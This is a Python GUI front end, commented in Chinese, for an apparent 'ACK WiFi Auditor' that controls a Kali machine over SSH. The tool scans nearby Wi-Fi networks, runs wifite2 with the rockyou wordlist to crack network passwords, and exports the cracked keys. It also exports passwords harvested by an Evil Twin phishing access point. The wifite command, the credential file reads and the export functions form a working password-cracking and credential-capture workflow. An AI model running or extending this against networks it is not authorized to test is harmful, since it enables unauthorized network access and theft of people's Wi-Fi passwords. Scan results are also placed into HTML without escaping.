"""
ACK WiFi Auditor - GUI 入口
现代浅色窗口界面，复用原有 SSH/攻击逻辑
所有耗时操作放后台线程，前端轮询进度，不卡窗口
"""
import webview
import sys
import os
import threading

# === 关键：windowed 打包后无控制台，core 模块大量 print() 会崩 ===
# 把 stdout/stderr 重定向到空设备，防止 print 抛 AttributeError
import io
_devnull = io.StringIO()
if sys.stdout is None:
    sys.stdout = _devnull
if sys.stderr is None:
    sys.stderr = _devnull

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import ACK_Kali_WiFi_Auditor as core

window = None
state_lock = threading.Lock()

task_state = {
    "connect": {"running": False, "done": False, "ok": False, "message": "", "progress": ""},
    "scan":    {"running": False, "done": False, "ok": False, "message": "", "rows": "", "progress": ""},
    "wifite":  {"running": False, "done": False, "ok": False, "message": "", "progress": ""},
}
stop_flags = {"scan": False, "wifite": False}


def set_state(key, **kw):
    with state_lock:
        task_state[key].update(kw)


def get_state(key):
    with state_lock:
        return dict(task_state[key])


class Api:
    def minimize(self):
        if window: window.minimize()

    def close(self):
        if window: window.destroy()

    # ---- 连接 ----
    def connect_kali_auto(self):
        if task_state["connect"]["running"]:
            return "already"
        set_state("connect", running=True, done=False, ok=False, message="", progress="正在启动探测线程...")

        def worker():
            try:
                set_state("connect", progress="正在识别本机 VMware 网段...")
                import io
                from contextlib import redirect_stdout
                buf = io.StringIO()
                with redirect_stdout(buf):
                    host = core.discover_kali_host()
                if not host:
                    set_state("connect", running=False, done=True, ok=False,
                              message="自动探测失败：网段内没找到开 22 端口的 Kali。\n可尝试手动输入地址。",
                              progress="探测完成")
                    return
                set_state("connect", progress=f"发现 Kali：{host}，正在 SSH 登录...")
                ok, info = core.gui_connect(host)
                if ok:
                    set_state("connect", running=False, done=True, ok=True,
                              message=f"[成功] 已连接 {host}\n{info}", progress="连接成功")
                else:
                    set_state("connect", running=False, done=True, ok=False,
                              message=f"SSH 登录失败（{host}）：{info}", progress="登录失败")
            except Exception as e:
                set_state("connect", running=False, done=True, ok=False, message=f"异常：{e}", progress="出错")

        threading.Thread(target=worker, daemon=True).start()
        return "started"

    def connect_kali_manual(self, ip):
        if task_state["connect"]["running"]:
            return "already"
        ip = (ip or "").strip()
        if not ip:
            return "empty"
        set_state("connect", running=True, done=False, ok=False, message="", progress=f"正在连接 {ip}...")

        def worker():
            try:
                ok, info = core.gui_connect(ip)
                if ok:
                    set_state("connect", running=False, done=True, ok=True,
                              message=f"[成功] 已连接 {ip}\n{info}", progress="连接成功")
                else:
                    set_state("connect", running=False, done=True, ok=False,
                              message=f"连接失败：{ip}\n{info}", progress="连接失败")
            except Exception as e:
                set_state("connect", running=False, done=True, ok=False, message=f"异常：{e}", progress="出错")

        threading.Thread(target=worker, daemon=True).start()
        return "started"

    def get_connect_state(self):
        s = get_state("connect")
        s["connected"] = core.ssh_connected
        return s

    def disconnect_kali(self):
        core.disconnect_kali()
        set_state("connect", running=False, done=False, ok=False, message="已断开", progress="")
        return "ok"

    # ---- 扫描 ----
    def scan_wifi(self, mode="standard"):
        if task_state["scan"]["running"]:
            return "already"
        if not core.ssh_connected:
            return "not_connected"
        mode_name = {"quick": "快速(25秒)", "standard": "标准(45秒)",
                     "deep": "深度(分频段两轮)", "active": "主动(iw scan)"}.get(mode, mode)
        set_state("scan", running=True, done=False, ok=False, message="", rows="",
                  progress=f"{mode_name}：切换 USB 网卡 + 开启监听...")

        def worker():
            try:
                nets = core.gui_scan(mode)
                rows = ""
                for n in nets:
                    rows += (
                        f"<tr style='cursor:pointer' onclick='pickTarget(\"{n['ssid']}\",\"{n['bssid']}\",\"{n['channel']}\")'>"
                        f"<td>{n['ssid']}</td>"
                        f"<td>{n.get('band','')}</td>"
                        f"<td>{n['channel']}</td>"
                        f"<td>{n['signal']}</td>"
                        f"<td>{n.get('security','')}</td></tr>"
                    )
                set_state("scan", running=False, done=True, ok=True,
                          rows=rows, progress=f"扫描完成，共 {len(nets)} 个网络")
            except Exception as e:
                set_state("scan", running=False, done=True, ok=False,
                          message=f"扫描异常：{e}", progress="出错")

        threading.Thread(target=worker, daemon=True).start()
        return "started"

    def get_scan_state(self):
        return get_state("scan")

    def stop_scan(self):
        """优雅停止扫描：标记 flag，worker 结束后输出已采集数据"""
        stop_flags["scan"] = True
        return "stopping"

    def clear_scan(self):
        try:
            core.gui_clear_scan()
            return "ok"
        except Exception as e:
            return str(e)

    # ---- wifite2 全自动 ----
    def start_wifite(self, minutes=20):
        if task_state["wifite"]["running"]:
            return "already"
        if not core.ssh_connected:
            return "not_connected"
        stop_flags["wifite"] = False
        set_state("wifite", running=True, done=False, ok=False,
                  message="", progress=f"启动 wifite2，运行 {minutes} 分钟...")

        def worker():
            try:
                if not core.ensure_adapter_and_monitor():
                    set_state("wifite", running=False, done=True, ok=False,
                              message="监听网卡未就绪", progress="失败")
                    return
                set_state("wifite", progress="启动 wifite2 扫描所有网络...")
                # 后台跑，循环读日志
                cmd = (f"cd {core.WORK_DIR} && "
                       f"script -qec \"wifite --dict /usr/share/wordlists/rockyou.txt "
                       f"--kill -mac -p 90\" /dev/null 2>&1")
                core.execute_remote("pkill -f wifite", True, timeout=10)
                _, out, err = core.execute_remote(cmd, True, timeout=int(minutes) * 60)
                # 结束后读已采集的破解结果
                _, cracked, _ = core.execute_remote(
                    "cat /root/.wifite/cracked.json 2>/dev/null; "
                    "ls -la /root/.wifite/ 2>/dev/null", timeout=10)
                tail = (out or "")[-1500:]
                msg = "=== wifite2 运行结束 ===\n\n"
                msg += "--- 已采集数据 ---\n"
                msg += (cracked or "（暂无破解结果）") + "\n\n--- 运行日志尾部 ---\n"
                msg += tail
                set_state("wifite", running=False, done=True, ok=True,
                          message=msg, progress="运行结束")
            except Exception as e:
                set_state("wifite", running=False, done=True, ok=False,
                          message=f"wifite 异常：{e}", progress="出错")

        threading.Thread(target=worker, daemon=True).start()
        return "started"

    def stop_wifite(self):
        """优雅停止 wifite：杀进程后输出已采集数据"""
        stop_flags["wifite"] = True
        try:
            core.execute_remote("pkill -INT wifite", True, timeout=10)
        except Exception:
            pass
        set_state("wifite", progress="正在停止并保存已采集数据...")
        return "stopping"

    def get_wifite_state(self):
        return get_state("wifite")

    # ---- 导出（原生保存对话框） ----
    def _save_dialog(self, title, default_name, file_types):
        """弹原生保存对话框，返回用户选的路径，取消返回 None。"""
        if not window:
            return None
        result = window.create_file_dialog(
            webview.SAVE_DIALOG,
            save_filename=default_name,
            file_types=file_types,
        )
        # pywebview 返回 list 或 str
        if isinstance(result, list):
            return result[0] if result else None
        return result

    def export_scan_csv(self):
        """导出扫描结果为 CSV。"""
        import csv, io
        nets = core.wifi_networks
        if not nets:
            return "no_data"
        path = self._save_dialog(
            "导出扫描结果", "wifi_scan.csv",
            [("CSV 文件", "*.csv"), ("所有文件", "*.*")])
        if not path:
            return "cancelled"
        try:
            buf = io.StringIO()
            w = csv.writer(buf)
            w.writerow(["SSID", "BSSID", "频段", "信道", "信号", "加密", "客户端数"])
            for n in nets:
                w.writerow([n.get("ssid",""), n.get("bssid",""), n.get("band",""),
                            n.get("channel",""), n.get("signal",""),
                            n.get("security",""), n.get("clients","0")])
            with open(path, "w", encoding="utf-8-sig", newline="") as f:
                f.write(buf.getvalue())
            return f"ok:{path}:{len(nets)}"
        except Exception as e:
            return f"error:{e}"

    def export_capture_csv(self):
        """导出 Evil Twin 捕获凭证为 CSV（从 Kali 拉取）。"""
        import csv, io
        if not core.ssh_connected:
            return "not_connected"
        _, text, _ = core.execute_remote(f"cat {core.WORK_DIR}/evil/creds.txt 2>/dev/null", timeout=10)
        rows = []
        for line in (text or "").splitlines():
            parts = line.split("\t")
            if len(parts) >= 2:
                rows.append(parts)
        if not rows:
            return "no_data"
        path = self._save_dialog(
            "导出捕获凭证", "evil_twin_creds.csv",
            [("CSV 文件", "*.csv"), ("所有文件", "*.*")])
        if not path:
            return "cancelled"
        try:
            buf = io.StringIO()
            w = csv.writer(buf)
            w.writerow(["时间", "客户端IP", "密码"])
            for r in rows:
                w.writerow(r)
            with open(path, "w", encoding="utf-8-sig", newline="") as f:
                f.write(buf.getvalue())
            return f"ok:{path}:{len(rows)}"
        except Exception as e:
            return f"error:{e}"

    def export_wifite_json(self):
        """导出 wifite 破解结果为结构化 JSON。"""
        import json
        if not core.ssh_connected:
            return "not_connected"
        _, text, _ = core.execute_remote(
            "cat /root/.wifite/cracked.json 2>/dev/null", timeout=10)
        if not text or "No such file" in text:
            return "no_data"
        path = self._save_dialog(
            "导出破解结果", "wifite_cracked.json",
            [("JSON 文件", "*.json"), ("所有文件", "*.*")])
        if not path:
            return "cancelled"
        try:
            with open(path, "w", encoding="utf-8") as f:
                f.write(text)
            return f"ok:{path}"
        except Exception as e:
            return f"error:{e}"


def main():
    global window
    api = Api()

    # 用 Windows API 取真实屏幕分辨率（比 webview.screens 可靠）
    try:
        import ctypes
        user32 = ctypes.windll.user32
        sw = user32.GetSystemMetrics(0)  # SM_CXSCREEN
        sh = user32.GetSystemMetrics(1)  # SM_CYSCREEN
    except Exception:
        sw, sh = 1920, 1080
    w, h = 1000, 680
    x, y = (sw - w) // 2, (sh - h) // 2

    window = webview.create_window(
        "ACK WiFi Auditor",
        os.path.join(os.path.dirname(os.path.abspath(__file__)), "gui", "index.html"),
        js_api=api,
        width=w, height=h,
        x=x, y=y,   # 绝对居中
        min_size=(900, 600),
        frameless=False,
    )
    webview.start(debug=False)


if __name__ == "__main__":
    main()
